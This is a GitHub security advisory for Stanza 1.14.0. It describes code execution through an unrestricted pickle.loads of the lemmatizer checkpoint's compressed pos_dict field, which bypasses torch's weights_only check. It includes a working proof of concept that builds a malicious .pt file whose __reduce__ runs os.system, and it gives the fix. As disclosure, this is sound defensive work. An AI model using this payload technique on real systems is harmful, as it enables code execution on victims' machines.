---
id: "ghsa-gh9r-c94j-cmp5"
title: "GHSA-gh9r-c94j-cmp5: Stanza: RCE via pickle deserialization in the lemmatizer"
aliases:
  - "GHSA-gh9r-c94j-cmp5"
  - "CVE-2026-115878"
order: 79738896
ghsa:
  id: "GHSA-gh9r-c94j-cmp5"
  severity: "HIGH"
  published: "2026-11-03T20:29:16Z"
  modified: "2026-11-03T20:29:16Z"
  ecosystems:
    - "PyPI"
  packages:
    - "stanza"
  cwes:
    - "CWE-502"
    - "CWE-94"
---

# GHSA-gh9r-c94j-cmp5: Stanza: RCE via pickle deserialization in the lemmatizer

| Field | Value |
| --- | --- |
| Advisory | GHSA-gh9r-c94j-cmp5 |
| Aliases | CVE-2026-115878 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-502](https://cwe.mitre.org/data/definitions/502.html), [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-11-03T20:29:16Z |
| Modified | 2026-11-03T20:29:16Z |
| Reviewed by GitHub | 2026-11-03T20:29:16Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | stanza | introduced 1.14.0, fixed 1.15.0; versions 1.14.0 |  |

## Details

#### TL;DR

Loading an attacker-supplied lemma `.pt` runs arbitrary code as the loading user. Since 1.14.0 the lemmatizer stores `pos_dict` as a gzip-compressed pickle in the checkpoint's `dicts` field (a `bytes` value). `torch.load(weights_only=True)` treats `bytes` as a primitive and passes it through unexamined, so its allowlist never sees the inner stream. `Trainer.load` then feeds those bytes to an **unrestricted `pickle.loads`**: the only bare `pickle.loads` in the tree. Result: `weights_only=True` gives no protection here, and model loading executes code.

Confirmed end-to-end against stanza 1.14.0 / PyTorch 2.13.0 / CPython 3.13.7: a crafted checkpoint whose payload `__reduce__` returns `(os.system, (cmd,))` ran the command at load time (marker file showed `uid=501(...)`, `executed_by=...`).

A downstream user is vulnerable whenever they build a pipeline that loads a caller-supplied lemmatizer checkpoint. i.e. `stanza.Pipeline(lang=..., processors="tokenize,pos,lemma", lemma_model_path="<attacker-influenced .pt>")` (or any equivalent load of an untrusted/shared lemma model through a custom registry) - since that call routes straight into `Trainer.load` -> `_unpack_pos_dict` and executes the embedded pickle at construction time.

#### The vulnerable path

`stanza/models/lemma/trainer.py`:

```python
# _pack_pos_dict (write side): pos_dict -> pickle -> gzip -> bytes, stored under checkpoint['dicts']

def _unpack_pos_dict(data):                 # line 54
    buf = io.BytesIO(data)
    with gzip.GzipFile(fileobj=buf, mode="rb") as gz:
        raw = gz.read()
    return pickle.loads(raw)                # <-- unrestricted default unpickler
```

```python
def load(self, filename, ...):              # line 365
    checkpoint = torch.load(filename, ..., weights_only=True)   # outer allowlist; bytes pass through intact
    ...
    if dicts_version == _DICTS_VERSION_POS:                     # dicts_version == 2 (current format)
        self.pos_dict = _unpack_pos_dict(checkpoint['dicts'])   # line 378, no validation
```

**Reachable from the documented API.** `stanza.Pipeline(..., lemma_model_path=<file>)` -> `LemmaProcessor._set_up_model` -> `Trainer(model_file=…)` -> `Trainer.load`. Any shared/distributed checkpoint, custom registry, or caller-supplied `lemma_model_path` reaches it. No checksum is applied to caller-supplied paths (MD5 verification exists only in the default registry download flow). Trigger is at pipeline construction, before any inference input is processed.

Note: this is **not** the `weights_only=False` fallback fixed under CVE-2026-54499: the outer load stays safe; the exposure is entirely the inner pickle.

#### Minimal PoC

```python
import gzip, io, os, pickle, tempfile, torch
from stanza.models.lemma.trainer import _unpack_pos_dict, _DICTS_VERSION_POS

MARKER = os.path.join(tempfile.gettempdir(), "stanza_lemma_poc_pwned")

class Payload:
    def __reduce__(self):
        return (os.system, ("id > %s 2>&1; echo executed_by=$(whoami) >> %s" % (MARKER, MARKER),))

buf = io.BytesIO()
with gzip.GzipFile(fileobj=buf, mode="wb") as gz:        # same shape as _pack_pos_dict()
    gz.write(pickle.dumps(Payload(), protocol=4))

ckpt = {"dicts": buf.getvalue(), "dicts_version": _DICTS_VERSION_POS}
pt = os.path.join(tempfile.gettempdir(), "evil_lemma.pt")
torch.save(ckpt, pt, _use_new_zipfile_serialization=False)

loaded = torch.load(pt, lambda s, l: s, weights_only=True)   # SUCCEEDS; dicts is bytes, intact
_unpack_pos_dict(loaded["dicts"])                            # == trainer.py:378 -> command runs
print("pwned:", open(MARKER).read().strip())
```

The PoC calls `_unpack_pos_dict` directly: the exact expression at `trainer.py:378`. Reaching it through `stanza.Pipeline(...)` additionally requires the crafted file to carry a well-formed `config`/`vocab` so `load` runs to line 378 (established by source review); the deserialization to execution step is confirmed at runtime.

#### Fix

Deserialize the inner stream with the `RestrictedUnpickler` the project already uses in `stanza/models/common/doc.py` (allowlists `tuple`/`list`/`dict` only):

```python
from stanza.models.common.doc import RestrictedUnpickler

def _unpack_pos_dict(data):
    buf = io.BytesIO(data)
    with gzip.GzipFile(fileobj=buf, mode="rb") as gz:
        raw = gz.read()
    return RestrictedUnpickler(io.BytesIO(raw)).load()
```

A legitimate `pos_dict` is a nested `{pos: {word: lemma}}` string mapping no class/function globals, so it loads cleanly, while any `os.system`-style payload is rejected by `find_class`. JSON would work equally well (all keys/values are strings) and remove pickle from this path entirely. Apply to both `_unpack_pos_dict` and, for forward compatibility, `_pack_pos_dict`.

## References

- WEB: <https://github.com/stanfordnlp/stanza/security/advisories/GHSA-gh9r-c94j-cmp5>
- WEB: <https://github.com/stanfordnlp/stanza/pull/1649>
- WEB: <https://github.com/stanfordnlp/stanza/commit/b21e1c9b47b4fccff21d3b0a6c0687a19410c2f0>
- PACKAGE: <https://github.com/stanfordnlp/stanza>
- WEB: <https://github.com/stanfordnlp/stanza/releases/tag/v1.15.0>
